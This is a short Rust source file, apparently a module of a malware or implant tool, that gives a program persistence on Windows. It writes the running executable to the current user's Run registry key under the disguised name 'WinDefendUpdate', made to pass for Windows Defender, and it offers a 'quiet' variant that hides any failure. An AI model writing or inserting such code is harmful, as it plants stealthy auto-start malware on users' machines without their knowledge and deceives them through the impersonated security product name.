// src/modules/persistence.rs
use serde_json::{json, Value};

#[cfg(windows)]
pub fn install() -> Value {
    use winreg::enums::*;
    use winreg::RegKey;
    let exe = std::env::current_exe().unwrap_or_default();
    let exe_str = exe.to_string_lossy().to_string();
    let hkcu = RegKey::predef(HKEY_CURRENT_USER);
    let path = r"Software\Microsoft\Windows\CurrentVersion\Run";
    match hkcu.open_subkey_with_flags(path, KEY_SET_VALUE) {
        Ok(key) => {
            let _ = key.set_value("WinDefendUpdate", &exe_str);
            json!({"ok": true, "exe": exe_str})
        }
        Err(e) => json!({"error": e.to_string()}),
    }
}

#[cfg(not(windows))]
pub fn install() -> Value {
    json!({"error": "not windows"})
}

pub fn install_quiet() {
    let _ = install();
}
